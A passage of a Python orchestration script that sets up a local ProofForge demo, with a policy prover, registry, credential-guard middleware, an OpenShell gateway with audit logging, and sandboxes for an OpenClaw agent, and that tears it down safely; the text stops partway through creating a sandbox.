#!/usr/bin/env python3
"""ProofForge end-to-end live orchestrator (`make demo` and `make down`).

Runs the complete autonomous precision-CAD workshop on real NVIDIA OpenShell
and OpenClaw without mocks:
  1. Formal SMT policy containment proof via `openshell-prover` (worker PASS,
     overbroad candidate FAIL with exact counterexample).
  2. Local SQLite Forge Release Registry + strict-CSP 3D Workshop Console.
  3. Fail-closed OpenShell `PRE_CREDENTIALS` Supervisor Middleware (`proofforge-guard`).
  4. Dedicated OpenShell gateway emitting authentic OCSF v1.8.0 JSONL telemetry
     and holding the real shipper registry credential outside every sandbox.
  5. Zero-credential `pf-machinist` sandbox demonstrating kernel Landlock
     spec-tamper denial, L7 proxy exfiltration denial, Rev 1 STL generation
     with +0.800 mm mounting-hole pitch drift (watertight, yet Ghost Gauge CLASH),
     and inspection-driven regeneration of nominal Rev 2 (`64.000 mm`).
  6. Trusted independent raw-binary STL metrology Inspector signing HMAC-SHA256
     `FAIL`/`PASS` receipts outside agent write scope.
  7. Live OpenClaw (`@openclaw/openshell-sandbox`, `mode: "remote"`,
     `autoProviders: false`) executing inside NVIDIA OpenShell to:
       - Attempt Rev 1 draft -> blocked BEFORE credential injection (`403`
         `unverified_artifact_digest` from `proofforge-guard`),
       - Draft verified Rev 2 -> allowed by middleware -> OpenShell injects real
         credential -> `201 DRAFT_PENDING_HUMAN_APPROVAL`,
       - Verify direct `/v1/publish/1` stays blocked (`403`).
  8. Capture untouched supervisor OCSF v1.8.0 `OCSF-JSON` streams strictly from
     live containers owned by this run so the Workshop Console and `make verify`
     inspect 100% genuine, non-fabricated enforcement evidence.
"""

from __future__ import annotations

import argparse
from datetime import datetime, timezone
import json
import os
from pathlib import Path
import secrets
import shlex
import shutil
import signal
import subprocess
import sys
import time
import urllib.error
import urllib.request

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from proofforge.metrology import inspect_stl_file
from proofforge.receipts import sha256_file, sign_inspection_receipt

GATEWAY_NAME = "proofforge-local"
GATEWAY_PORT = 17670
REGISTRY_PORT = 18400
MIDDLEWARE_PORT = 50051
PROVIDER_NAME = "pf-registry"
DEFAULT_SANDBOX_IMAGE = os.environ.get("PROOFFORGE_SANDBOX_IMAGE", "proofforge-sandbox:0.1.12")
DEFAULT_SUPERVISOR_IMAGE = os.environ.get(
    "PROOFFORGE_SUPERVISOR_IMAGE", "quay.io/ai-openshell/supervisor:0.1.12"
)


def _utc_now() -> str:
    return datetime.now(timezone.utc).isoformat().replace("+00:00", "Z")


def _log(step: str, msg: str) -> None:
    print(f"[{step}] {msg}", flush=True)


def _scrub_text(text: str, secrets_list: list[str] | None) -> str:
    if not secrets_list:
        return text
    cleaned = text
    for sec in secrets_list:
        if sec:
            cleaned = cleaned.replace(sec, "<REDACTED>")
    return cleaned


def _run(
    cmd: list[str],
    *,
    env: dict[str, str] | None = None,
    cwd: Path | None = None,
    timeout: float = 120.0,
    check: bool = True,
    redact_values: list[str] | None = None,
) -> subprocess.CompletedProcess[str]:
    safe_cmd = [
        _scrub_text(arg, redact_values)
        for arg in cmd
    ]
    try:
        proc = subprocess.run(
            cmd,
            cwd=str(cwd or ROOT),
            env=env,
            capture_output=True,
            text=True,
            timeout=timeout,
            check=False,
        )
    except subprocess.TimeoutExpired as exc:
        out_raw = exc.stdout.decode("utf-8", errors="replace") if isinstance(exc.stdout, bytes) else (exc.stdout or "")
        err_raw = exc.stderr.decode("utf-8", errors="replace") if isinstance(exc.stderr, bytes) else (exc.stderr or "")
        # Scrub full output BEFORE tail-truncating so secrets straddling the cut boundary never leak.
        out_clean = _scrub_text(out_raw, redact_values)
        err_clean = _scrub_text(err_raw, redact_values)
        raise RuntimeError(
            f"Command timed out after {timeout}s: {' '.join(safe_cmd)}\n"
            f"STDOUT:\n{out_clean[-1200:]}\n"
            f"STDERR:\n{err_clean[-1200:]}"
        ) from None
    out_clean = _scrub_text(proc.stdout or "", redact_values) if redact_values else (proc.stdout or "")
    err_clean = _scrub_text(proc.stderr or "", redact_values) if redact_values else (proc.stderr or "")
    if check and proc.returncode != 0:
        raise RuntimeError(
            f"Command failed ({proc.returncode}): {' '.join(safe_cmd)}\n"
            f"STDOUT:\n{out_clean[-1200:]}\n"
            f"STDERR:\n{err_clean[-1200:]}"
        )
    if redact_values:
        return subprocess.CompletedProcess(safe_cmd, proc.returncode, out_clean, err_clean)
    return proc


def _docker_cmd(args: list[str]) -> list[str]:
    # Prefer direct `docker`; if the caller's shell needs `sg docker` (fresh group add), handle it cleanly.
    if subprocess.run(["docker", "info"], capture_output=True, check=False).returncode == 0:
        return ["docker", *args]
    import shlex

    return ["sg", "docker", "-c", "docker " + " ".join(shlex.quote(a) for a in args)]


def _detect_middleware_python() -> str:
    """Locate a Python interpreter that has grpc + protobuf installed."""
    candidates = [
        os.environ.get("PROOFFORGE_VENV_PYTHON", ""),
        str(Path.home() / "proofforge-venv" / "bin" / "python"),
        str(ROOT / ".venv" / "bin" / "python"),
        sys.executable,
    ]
    for cand in candidates:
        if not cand or not Path(cand).is_file():
            continue
        res = subprocess.run(
            [cand, "-c", "import grpc, google.protobuf"],
            capture_output=True,
            check=False,
        )
        if res.returncode == 0:
            return cand
    raise RuntimeError(
        "No Python environment with grpcio + protobuf found. "
        "Install middleware/requirements.txt or set PROOFFORGE_VENV_PYTHON."
    )


def _load_pids(state_dir: Path) -> dict[str, dict]:
    p = state_dir / "pids.json"
    if not p.is_file():
        return {}
    try:
        data = json.loads(p.read_text(encoding="utf-8"))
        out: dict[str, dict] = {}
        for k, v in data.items():
            if isinstance(v, dict) and isinstance(v.get("pid"), int):
                out[k] = v
            elif isinstance(v, int):
                out[k] = {"pid": v, "pgid": None, "cmd_hint": ""}
        return out
    except Exception:
        return {}


def _save_pids(state_dir: Path, pids: dict[str, dict]) -> None:
    (state_dir / "pids.json").write_text(json.dumps(pids, indent=2) + "\n", encoding="utf-8")


def _record_proc(pids: dict[str, dict], role: str, proc: subprocess.Popen, cmd_hint: str) -> None:
    try:
        pgid = os.getpgid(proc.pid)
    except OSError:
        pgid = proc.pid
    pids[role] = {"pid": proc.pid, "pgid": pgid, "cmd_hint": cmd_hint}


def _read_proc_cmdline(pid: int) -> str:
    proc_cmd = Path(f"/proc/{pid}/cmdline")
    if proc_cmd.is_file():
        try:
            return proc_cmd.read_bytes().replace(b"\x00", b" ").decode("utf-8", errors="replace").strip()
        except OSError:
            return ""
    res = subprocess.run(["ps", "-p", str(pid), "-o", "command="], capture_output=True, text=True, check=False)
    return res.stdout.strip() if res.returncode == 0 else ""


def _terminate_proc_entry(entry: dict) -> bool:
    """Terminate a ProofForge-owned process group ONLY after verifying live cmdline and PGID identity."""
    pid = int(entry.get("pid") or 0)
    saved_pgid = entry.get("pgid")
    cmd_hint = str(entry.get("cmd_hint") or "").strip()
    if pid <= 1 or not isinstance(saved_pgid, int) or saved_pgid != pid or not cmd_hint:
        return False
    live_cmd = _read_proc_cmdline(pid)
    if not live_cmd or cmd_hint not in live_cmd:
        # PID was reused or cmdline unavailable; fail closed and refuse to signal.
        return False
    try:
        live_pgid = os.getpgid(pid)
    except OSError:
        return False
    if live_pgid != saved_pgid:
        # PGID mismatch means this is not our recorded session leader; never fall back to os.kill(pid).
        return False
    try:
        os.killpg(live_pgid, signal.SIGTERM)
    except (ProcessLookupError, PermissionError):
        return False
    deadline = time.time() + 5.0
    while time.time() < deadline:
        try:
            os.kill(pid, 0)
            time.sleep(0.2)
        except ProcessLookupError:
            return True
    # Re-verify cmdline and PGID before escalating to SIGKILL.
    if cmd_hint not in _read_proc_cmdline(pid):
        return False
    try:
        if os.getpgid(pid) != saved_pgid:
            return False
        os.killpg(live_pgid, signal.SIGKILL)
    except OSError:
        pass
    return True


def _openshell_cmd(*args: str, gateway: bool = True) -> list[str]:
    """Build an openshell CLI invocation pinned strictly to ProofForge's dedicated gateway."""
    if gateway:
        return ["openshell", "--gateway", GATEWAY_NAME, *args]
    return ["openshell", *args]


def _list_sandboxes() -> tuple[bool, list[tuple[str, str]]]:
    """Parse `openshell --gateway proofforge-local sandbox list`; returns (ok, [(name, phase), ...])."""
    res = _run(_openshell_cmd("sandbox", "list"), check=False)
    if res.returncode != 0:
        return False, []
    out: list[tuple[str, str]] = []
    for line in res.stdout.splitlines():
        cols = line.split()
        if len(cols) < 2 or cols[0].upper() == "NAME":
            continue
        out.append((cols[0], cols[-1]))
    return True, out


def _restore_prior_gateway(state_dir: Path) -> None:
    """Conditionally restore the operator's prior active_gateway only if it still points at proofforge-local."""
    prior_file = state_dir / "prior_active_gateway.txt"
    if not prior_file.is_file():
        return
    prior_val = prior_file.read_text(encoding="utf-8").strip()
    active_path = Path.home() / ".config" / "openshell" / "active_gateway"
    try:
        current_val = active_path.read_text(encoding="utf-8").strip() if active_path.is_file() else ""
        if current_val != GATEWAY_NAME:
            # Operator switched gateways manually during the run; do not overwrite their selection.
            return
        if prior_val == "__NONE__":
            active_path.unlink(missing_ok=True)
        elif prior_val:
            active_path.parent.mkdir(parents=True, exist_ok=True)
            active_path.write_text(prior_val, encoding="utf-8")
            _log("down", f"Restored prior active OpenShell gateway: {prior_val}")
    finally:
        prior_file.unlink(missing_ok=True)


def teardown(state_dir: Path) -> int:
    """Stop and remove ONLY ProofForge-owned sandboxes and background processes."""
    _log("down", f"Tearing down ProofForge state in {state_dir}")

    # 1. Remove ONLY sandboxes explicitly recorded as owned by this ProofForge run,
    #    pinned strictly to ProofForge's dedicated gateway (`proofforge-local`).
    sb_file = state_dir / "sandboxes.json"
    if shutil.which("openshell") and sb_file.is_file():
        owned: list[str] = []
        try:
            loaded = json.loads(sb_file.read_text(encoding="utf-8"))
            if isinstance(loaded, list):
                owned = [str(x) for x in loaded if isinstance(x, str) and x.strip()]
        except Exception:
            owned = []
        for name in sorted(set(owned)):
            r = _run(_openshell_cmd("sandbox", "delete", name), check=False, timeout=20.0)
            if r.returncode == 0:
                _log("down", f"Deleted ProofForge-owned OpenShell sandbox: {name}")
        sb_file.unlink(missing_ok=True)

    # 2. Terminate only verified ProofForge-owned daemon processes (checking live command & pgid).
    pids = _load_pids(state_dir)
    for role in ("machinist_holder", "shipper_holder", "gateway", "middleware", "registry"):
        entry = pids.get(role)
        if entry and _terminate_proc_entry(entry):
            _log("down", f"Stopped {role} (PID {entry.get('pid')})")
    if (state_dir / "pids.json").is_file():
        (state_dir / "pids.json").unlink()

    # 3. Restore operator's pre-existing active gateway selection.
    _restore_prior_gateway(state_dir)
    _log("down", "Teardown complete.")
    return 0


def _wait_http_200(url: str, timeout_s: float = 20.0) -> None:
    deadline = time.time() + timeout_s
    last_err = ""
    while time.time() < deadline:
        try:
            with urllib.request.urlopen(url, timeout=2.0) as resp:
                if resp.status == 200:
                    return
        except Exception as exc:
            last_err = str(exc)
        time.sleep(0.25)
    raise RuntimeError(f"Timed out waiting for {url}: {last_err}")


def _http_json(
    url: str,
    *,
    method: str = "GET",
    payload: dict | None = None,
    headers: dict[str, str] | None = None,
    timeout_s: float = 10.0,
) -> tuple[int, dict]:
    raw = json.dumps(payload).encode("utf-8") if payload is not None else None
    req_headers = {"Accept": "application/json", **(headers or {})}
    if raw is not None:
        req_headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=raw, headers=req_headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout_s) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            return resp.status, (json.loads(body) if body.strip() else {})
    except urllib.error.HTTPError as err:
        body = err.read().decode("utf-8", errors="replace")
        try:
            parsed = json.loads(body) if body.strip() else {}
        except json.JSONDecodeError:
            parsed = {"raw": body}
        return err.code, parsed


def _run_prover_pair(artifacts_dir: Path) -> None:
    """Run real openshell-prover SMT containment proofs and save untouched JSON."""
    boundary = ROOT / "policies" / "boundary.yaml"
    cases = [
        ("prover_worker.json", ROOT / "policies" / "worker.yaml", "within_boundary"),
        ("prover_overbroad.json", ROOT / "policies" / "overbroad_candidate.yaml", "exceeds_boundary"),
    ]
    for out_name, policy_path, expected in cases:
        proc = _run(
            [
                "openshell-prover",
                "check",
                str(policy_path),
                "--boundary",
                str(boundary),
                "--output",
                "json",
            ],
            check=False,
        )
        raw_out = proc.stdout.strip()
        try:
            parsed = json.loads(raw_out) if raw_out else {}
        except json.JSONDecodeError as exc:
            raise RuntimeError(f"openshell-prover produced non-JSON output: {exc}\n{raw_out}") from exc
        record = {
            "policy": str(policy_path.relative_to(ROOT)),
            "boundary": str(boundary.relative_to(ROOT)),
            "exit_code": proc.returncode,
            **parsed,
        }
        (artifacts_dir / out_name).write_text(json.dumps(record, indent=2) + "\n", encoding="utf-8")
        actual = record.get("result")
        _log("prover", f"{policy_path.name} vs boundary.yaml -> {actual} (exit {proc.returncode})")
        if actual != expected:
            raise RuntimeError(f"Unexpected prover verdict for {policy_path.name}: expected {expected}, got {actual}")


def _write_gateway_config(state_dir: Path, ocsf_dir: Path, run_label: str) -> Path:
    gw_toml = state_dir / "gateway.toml"
    gw_toml.write_text(
        f"""[openshell]
version = 2

[openshell.gateway]
name = "proofforge-gateway"
bind_address = "127.0.0.1:{GATEWAY_PORT}"
compute_driver = "docker"
disable_tls = true

[openshell.gateway.auth]
allow_unauthenticated_users = true

[openshell.gateway.audit]
capture_exec_command = true

[openshell.gateway.ocsf_log]
path = "{ocsf_dir / 'gateway-ocsf.jsonl'}"

[openshell.drivers.docker]
socket_path = "/var/run/docker.sock"
image_pull_policy = "if_not_present"
sandbox_label = "{run_label}"
supervisor_network_mode = "host"
supervisor_image = "{DEFAULT_SUPERVISOR_IMAGE}"

[[openshell.supervisor.middleware]]
name = "proofforge-guard"
grpc_endpoint = "http://127.0.0.1:{MIDDLEWARE_PORT}"
allow_insecure_transport = true
max_payload_bytes = 262144
binding_policy = "allowlist"
bindings = ["http_request_pre_credentials"]
timeout = "2s"
""",
        encoding="utf-8",
    )
    return gw_toml


def _register_local_gateway(state_dir: Path) -> None:
    """Register dedicated `proofforge-local` gateway while saving the operator's prior active gateway."""
    cfg_root = Path.home() / ".config" / "openshell"
    gw_dir = cfg_root / "gateways" / GATEWAY_NAME
    gw_dir.mkdir(parents=True, exist_ok=True)
    meta = {
        "name": GATEWAY_NAME,
        "gateway_endpoint": f"http://127.0.0.1:{GATEWAY_PORT}",
        "is_remote": False,
        "gateway_port": 0,
        "auth_mode": "plaintext",
    }
    (gw_dir / "metadata.json").write_text(json.dumps(meta, indent=2), encoding="utf-8")

    active_path = cfg_root / "active_gateway"
    prior_file = state_dir / "prior_active_gateway.txt"
    if not prior_file.is_file():
        if active_path.is_file():
            prior_val = active_path.read_text(encoding="utf-8").strip()
            prior_file.write_text(prior_val or "__NONE__", encoding="utf-8")
        else:
            prior_file.write_text("__NONE__", encoding="utf-8")
    active_path.write_text(GATEWAY_NAME, encoding="utf-8")


def _configure_openshell_provider(shipper_token: str) -> None:
    """Idempotently lint/import the provider profile and register the OpenShell provider outside sandboxes."""
    profile_path = ROOT / "policies" / "proofforge-registry-provider.yaml"
    # Remove any prior provider + custom profile cleanly on proofforge-local only.
    _run(_openshell_cmd("provider", "delete", PROVIDER_NAME), check=False)
    _run(_openshell_cmd("provider", "profile", "delete", "proofforge-registry"), check=False)
    _run(_openshell_cmd("provider", "profile", "lint", "--file", str(profile_path)), check=True)
    _run(_openshell_cmd("provider", "profile", "import", "--file", str(profile_path)), check=True)
    _run(
        _openshell_cmd(
            "provider",
            "create",
            "--name",
            PROVIDER_NAME,
            "--type",
            "proofforge-registry",
            "--credential",
            f"PROOFFORGE_SHIPPER_TOKEN={shipper_token}",
        ),
        check=True,
        redact_values=[shipper_token],
    )
    _log("openshell", f"Registered provider `{PROVIDER_NAME}` (real token held outside sandboxes)")


def _sandbox_ssh_config(sandbox_name: str, state_dir: Path) -> tuple[Path, str]:
    cfg_path = state_dir / "logs" / f"ssh-{sandbox_name}.cfg"
    res = _run(_openshell_cmd("sandbox", "ssh-config", sandbox_name), check=True)
    cfg_path.write_text(res.stdout, encoding="utf-8")
    cfg_path.chmod(0o600)
    host_alias = f"openshell-{sandbox_name}.default"
    for line in res.stdout.splitlines():
        s = line.strip()
        if s.lower().startswith("host "):
            host_alias = s.split()[1]
            break
    return cfg_path, host_alias


def _sandbox_exec(
    ssh_info: tuple[Path, str], command: str, timeout: float = 60.0
) -> subprocess.CompletedProcess[str]:
    ssh_cfg, host_alias = ssh_info
    return _run(
        ["ssh", "-F", str(ssh_cfg), host_alias, command],
        check=False,
        timeout=timeout,
    )


def _wait_sandbox_ready(sandbox_name: str, timeout_s: float = 45.0) -> None:
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        ok, items = _list_sandboxes()
        if ok:
            for name, phase in items:
                if name == sandbox_name and phase.lower() == "ready":
                    return
        time.sleep(1.0)
    raise RuntimeError(f"Sandbox {sandbox_name} did not reach Ready within {timeout_s}s")


def _detect_model_config() -> tuple[str, dict]:
    """Configure OpenClaw model provider from env keys or local zero-cost Ollama."""
    if os.environ.get("REQUESTY_API_KEY"):
        model_id = os.environ.get("PROOFFORGE_MODEL", "openai/gpt-4.1-mini")
        return f"requesty/{model_id}", {
            "requesty": {
                "baseUrl": "https://router.requesty.ai/v1",
                "apiKey": os.environ["REQUESTY_API_KEY"],
                "api": "openai-completions",
                "models": [
                    {
                        "id": model_id,
                        "name": f"Requesty {model_id}",
                        "reasoning": False,
                        "input": ["text"],
                        "contextWindow": 32768,
                        "maxTokens": 4096,
                    }
                ],
            }
        }

    # Default: zero-cost local Ollama.
    chosen = os.environ.get("PROOFFORGE_OLLAMA_MODEL", "")
    if not chosen:
        try:
            with urllib.request.urlopen("http://127.0.0.1:11434/api/tags", timeout=3.0) as resp:
                tags = json.loads(resp.read().decode("utf-8"))
                names = [m.get("name", "") for m in tags.get("models", [])]
                for pref in ("qwen2.5:7b", "qwen3:4b", "qwen2.5:3b"):
                    if pref in names:
                        chosen = pref
                        break
                if not chosen and names:
                    chosen = names[0]
        except Exception:
            chosen = "qwen2.5:7b"

    return f"ollama/{chosen}", {
        "ollama": {
            "baseUrl": "http://127.0.0.1:11434",
            "apiKey": "ollama-local",
            "api": "ollama",
            "models": [
                {
                    "id": chosen,
                    "name": f"Ollama {chosen}",
                    "reasoning": False,
                    "input": ["text"],
                    "cost": {"input": 0, "output": 0, "cacheRead": 0, "cacheWrite": 0},
                    "contextWindow": 8192,
                    "maxTokens": 2048,
                }
            ],
        }
    }


def _extract_json_object(text: str) -> dict | None:
    """Extract the top-level JSON object from CLI output that may have log lines around it."""
    start = text.find("{")
    end = text.rfind("}")
    if start == -1 or end == -1 or end <= start:
        return None
    try:
        parsed = json.loads(text[start : end + 1])
        return parsed if isinstance(parsed, dict) else None
    except json.JSONDecodeError:
        return None


def _inspect_run_docker_containers(
    run_label: str, *, isolation_role: str | None = None
) -> list[dict]:
    """Return Docker inspect metadata strictly for live OpenShell containers carrying this run's namespace label."""
    if not isinstance(run_label, str) or not run_label.strip():
        return []
    ps_args = [
        "ps",
        "-q",
        "--filter",
        "label=openshell.ai/managed-by=openshell",
        "--filter",
        f"label=openshell.ai/sandbox-namespace={run_label}",
    ]
    if isolation_role:
        ps_args.extend(["--filter", f"label=openshell.ai/isolation-role={isolation_role}"])
    ps_res = _run(_docker_cmd(ps_args), check=False)
    if ps_res.returncode != 0:
        return []
    cids = [line.strip() for line in ps_res.stdout.splitlines() if line.strip()]
    if not cids:
        return []
    insp = _run(_docker_cmd(["inspect", *cids]), check=False, timeout=20.0)
    if insp.returncode != 0 or not insp.stdout.strip():
        return []
    try:
        items = json.loads(insp.stdout)
    except json.JSONDecodeError:
        return []
    matched: list[dict] = []
    for item in items:
        if not isinstance(item, dict):
            continue
        labels = item.get("Config", {}).get("Labels")
        if not isinstance(labels, dict):
            continue
        if labels.get("openshell.ai/managed-by") != "openshell":
            continue
        if labels.get("openshell.ai/sandbox-namespace") != run_label:
            continue
        if isolation_role and labels.get("openshell.ai/isolation-role") != isolation_role:
            continue
        matched.append(item)
    return matched


def _extract_run_owned_oc_sandboxes(run_label: str) -> set[str]:
    """Return exact `oc-*` sandbox names strictly from OpenShell's canonical container labels for this run."""
    names: set[str] = set()
    for citem in _inspect_run_docker_containers(run_label):
        labels = citem.get("Config", {}).get("Labels")
        if not isinstance(labels, dict):
            continue
        sb_name = labels.get("openshell.ai/sandbox-name")
        if isinstance(sb_name, str) and sb_name.startswith("oc-"):
            names.add(sb_name)
    return names


def _export_supervisor_ocsf(ocsf_dir: Path, run_label: str, owned_sandboxes: list[str]) -> dict[str, int]:
    """Capture untouched `OCSF-JSON {...}` lines strictly from live OpenShell supervisor containers owned by this run."""
    if not owned_sandboxes:
        return {}
    counts: dict[str, int] = {}
    owned_set = {s for s in owned_sandboxes if isinstance(s, str) and s.strip()}
    for item in _inspect_run_docker_containers(run_label, isolation_role="supervisor"):
        cname = str(item.get("Name", "")).lstrip("/")
        labels = item.get("Config", {}).get("Labels")
        if not isinstance(labels, dict):
            continue
        sb_name = labels.get("openshell.ai/sandbox-name")
        if not isinstance(sb_name, str) or sb_name not in owned_set:
            continue
        cid = str(item.get("Id", "")) or cname
        logs = _run(_docker_cmd(["logs", cid]), check=False, timeout=30.0)
        combined = (logs.stdout or "") + "\n" + (logs.stderr or "")
        ocsf_lines = [line for line in combined.splitlines() if "OCSF-JSON {" in line]
        if not ocsf_lines:
            continue
        safe = "".join(c if c.isalnum() or c in "-_" else "_" for c in cname)
        out_path = ocsf_dir / f"supervisor-{safe}-ocsf.jsonl"
        out_path.write_text("\n".join(ocsf_lines) + "\n", encoding="utf-8")
        counts[out_path.name] = len(ocsf_lines)
    return counts


def run_demo(state_dir: Path, *, rebuild: bool = False) -> int:
    state_dir = state_dir.resolve()
    teardown(state_dir)

    # Create clean state directory layout with strict permissions for OpenClaw/OpenShell.
    for sub in ("tokens", "db", "artifacts", "ocsf", "logs", "os-state", "tls", "openclaw-state"):
        p = state_dir / sub
        p.mkdir(parents=True, exist_ok=True)
    # Clear stale run artifacts/ocsf/db from any previous run so every check is fresh.
    for stale_dir in (state_dir / "artifacts", state_dir / "ocsf", state_dir / "db"):
        for item in stale_dir.iterdir():
            if item.is_file():
                item.unlink()

    tokens_dir = state_dir / "tokens"
    artifacts_dir = state_dir / "artifacts"
    ocsf_dir = state_dir / "ocsf"
    logs_dir = state_dir / "logs"
    os_state_dir = state_dir / "os-state"
    tls_dir = state_dir / "tls"
    oc_state_dir = state_dir / "openclaw-state"

    # OpenClaw @openclaw/openshell-sandbox enforces non-group-writable policy hierarchy!
    # Put operator-owned policies in a dedicated 0700 directory outside agent workspaces.
    trusted_policy_dir = state_dir / "trusted-policies"
    trusted_policy_dir.mkdir(parents=True, exist_ok=True)
    state_dir.chmod(0o755)
    trusted_policy_dir.chmod(0o700)
    oc_state_dir.chmod(0o700)
    shipper_policy_copy = trusted_policy_dir / "shipper.yaml"
    shutil.copy2(ROOT / "policies" / "shipper.yaml", shipper_policy_copy)
    shipper_policy_copy.chmod(0o644)

    # Copy work order fixture into artifacts for Workshop Console rendering.
    spec_path = ROOT / "fixtures" / "work_order_np1225.json"
    shutil.copy2(spec_path, artifacts_dir / "work_order.json")

    # Generate ephemeral run tokens (never persisted in git or printed).
    shipper_tok = secrets.token_hex(24)
    inspector_tok = secrets.token_hex(24)
    receipt_sec = secrets.token_hex(32)
    for fname, val in [
        ("shipper.tok", shipper_tok),
        ("inspector.tok", inspector_tok),
        ("receipt.sec", receipt_sec),
    ]:
        tp = tokens_dir / fname
        tp.write_text(val + "\n", encoding="utf-8")
        tp.chmod(0o600)

    # Step 1: Ensure middleware gRPC stubs & sandbox image exist.
    mw_python = _detect_middleware_python()
    if not (ROOT / "middleware" / "gen" / "supervisor_middleware_pb2.py").is_file():
        _log("build", "Generating OpenShell SupervisorMiddleware gRPC stubs...")
        env = {**os.environ, "PYTHON": mw_python}
        _run(["bash", str(ROOT / "middleware" / "build_protos.sh")], env=env, check=True)

    img_check = _run(_docker_cmd(["image", "inspect", DEFAULT_SANDBOX_IMAGE]), check=False)
    if rebuild or img_check.returncode != 0:
        _log("build", f"Building sandbox container image `{DEFAULT_SANDBOX_IMAGE}`...")
        _run(
            _docker_cmd(
                [
                    "build",
                    "-t",
                    DEFAULT_SANDBOX_IMAGE,
                    "-f",
                    str(ROOT / "docker" / "Dockerfile.sandbox"),
                    str(ROOT),
                ]
            ),
            check=True,
            timeout=300.0,
        )

    # Step 2: Run formal SMT policy prover (`openshell-prover`).
    _run_prover_pair(artifacts_dir)

    pids: dict[str, dict] = {}
    run_id = secrets.token_hex(4)
    run_label = f"proofforge-{run_id}"
    mach_name = f"pf-mach-{run_id}"

    # Step 3: Start Forge Release Registry + strict-CSP Workshop Console.
    reg_log = (logs_dir / "registry.log").open("w", encoding="utf-8")
    reg_proc = subprocess.Popen(
        [
            sys.executable,
            "-B",
            "-m",
            "proofforge.registry",
            "--host",
            "127.0.0.1",
            "--port",
            str(REGISTRY_PORT),
            "--db",
            str(state_dir / "db" / "registry.sqlite"),
            "--shipper-token-file",
            str(tokens_dir / "shipper.tok"),
            "--inspector-token-file",
            str(tokens_dir / "inspector.tok"),
            "--receipt-secret-file",
            str(tokens_dir / "receipt.sec"),
            "--artifacts-dir",
            str(artifacts_dir),
            "--ocsf-dir",
            str(ocsf_dir),
            "--web-dir",
            str(ROOT / "web"),
        ],
        cwd=str(ROOT),
        stdout=reg_log,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )
    _record_proc(pids, "registry", reg_proc, "proofforge.registry")
    _save_pids(state_dir, pids)
    _wait_http_200(f"http://127.0.0.1:{REGISTRY_PORT}/v1/health")
    _log("registry", f"Forge Release Registry + Workshop Console live on http://127.0.0.1:{REGISTRY_PORT}/")

    # Step 4: Start fail-closed Pre-Credentials Supervisor Middleware (`proofforge-guard`).
    mw_log = (logs_dir / "middleware.log").open("w", encoding="utf-8")
    mw_proc = subprocess.Popen(
        [
            mw_python,
            "-B",
            str(ROOT / "middleware" / "proofforge_guard.py"),
            "--bind",
            f"127.0.0.1:{MIDDLEWARE_PORT}",
            "--registry-url",
            f"http://127.0.0.1:{REGISTRY_PORT}",
            "--audit-log",
            str(ocsf_dir / "middleware-guard.jsonl"),
        ],
        cwd=str(ROOT),
        stdout=mw_log,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )
    _record_proc(pids, "middleware", mw_proc, "proofforge_guard.py")
    _save_pids(state_dir, pids)
    time.sleep(1.2)
    if mw_proc.poll() is not None:
        raise RuntimeError(f"proofforge-guard exited early ({mw_proc.returncode}); check {logs_dir / 'middleware.log'}")
    _log("middleware", f"Fail-closed PRE_CREDENTIALS middleware live on 127.0.0.1:{MIDDLEWARE_PORT}")

    # Step 5: Generate local certs & launch dedicated OpenShell Gateway tagged with this run's unique label.
    _run(["openshell-gateway", "generate-certs", "--output-dir", str(tls_dir)], check=True)
    gw_toml = _write_gateway_config(state_dir, ocsf_dir, run_label)
    gw_env = {
        **os.environ,
        "HOME": str(os_state_dir),
        "XDG_STATE_HOME": str(os_state_dir),
        "OPENSHELL_LOCAL_TLS_DIR": str(tls_dir),
        "OPENSHELL_DB_URL": f"sqlite:{os_state_dir / 'openshell.db'}",
    }
    gw_log = (logs_dir / "gateway.log").open("w", encoding="utf-8")
    gw_bin = shutil.which("openshell-gateway") or "/usr/bin/openshell-gateway"
    # Ensure docker socket access when running in a fresh docker-group session.
    if subprocess.run(["docker", "info"], capture_output=True, check=False).returncode == 0:
        gw_cmd = [gw_bin, "--config", str(gw_toml)]
    else:
        gw_cmd = [
            "sg",
            "docker",
            "-c",
            f"HOME={shlex.quote(str(os_state_dir))} "
            f"XDG_STATE_HOME={shlex.quote(str(os_state_dir))} "
            f"OPENSHELL_LOCAL_TLS_DIR={shlex.quote(str(tls_dir))} "
            f"OPENSHELL_DB_URL={shlex.quote('sqlite:' + str(os_state_dir / 'openshell.db'))} "
            f"{shlex.quote(gw_bin)} --config {shlex.quote(str(gw_toml))}",
        ]
    gw_proc = subprocess.Popen(
        gw_cmd,
        cwd=str(ROOT),
        env=gw_env,
        stdout=gw_log,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )
    _record_proc(pids, "gateway", gw_proc, "openshell-gateway")
    _save_pids(state_dir, pids)
    _register_local_gateway(state_dir)

    # Wait for gateway health.
    deadline = time.time() + 25.0
    while time.time() < deadline:
        st = _run(_openshell_cmd("status"), check=False)
        if st.returncode == 0:
            break
        time.sleep(0.5)
    else:
        raise RuntimeError(f"OpenShell gateway did not come up; inspect {logs_dir / 'gateway.log'}")

    _run(_openshell_cmd("settings", "set", "--global", "--yes", "--key", "ocsf_json_enabled", "--value", "true"), check=True)
    _configure_openshell_provider(shipper_tok)
    _log("gateway", f"OpenShell gateway `{GATEWAY_NAME}` ready with OCSF v1.8.0 JSONL + middleware")

    # Fail closed if sandbox inventory on proofforge-local fails; use a run-unique machinist
    # sandbox name and record positive creation ownership strictly after verifying our creation process.
    pre_ok, pre_items = _list_sandboxes()
    if not pre_ok:
        raise RuntimeError("Failed to list sandboxes on dedicated gateway 'proofforge-local'; aborting fail-closed.")
    pre_existing_sbs = {nm for nm, _phase in pre_items}
    if mach_name in pre_existing_sbs:
        raise RuntimeError(f"Sandbox '{mach_name}' already exists on proofforge-local; refusing to adopt it.")
    owned_sandboxes: list[str] = []

    # Step 6: Launch zero-credential run-unique machinist sandbox for confinement probes + Rev 1 build.
    mach_log = (logs_dir / "machinist-create.log").open("w", encoding="utf-8")
    mach_proc = subprocess.Popen(
        _openshell_cmd(
            "sandbox",
            "create",
            "--name",
            mach_name,
            "--from",
            DEFAULT_SANDBOX_IMAGE,
            "--policy",
            str(ROOT / "policies" / "worker.yaml"),
            "--",
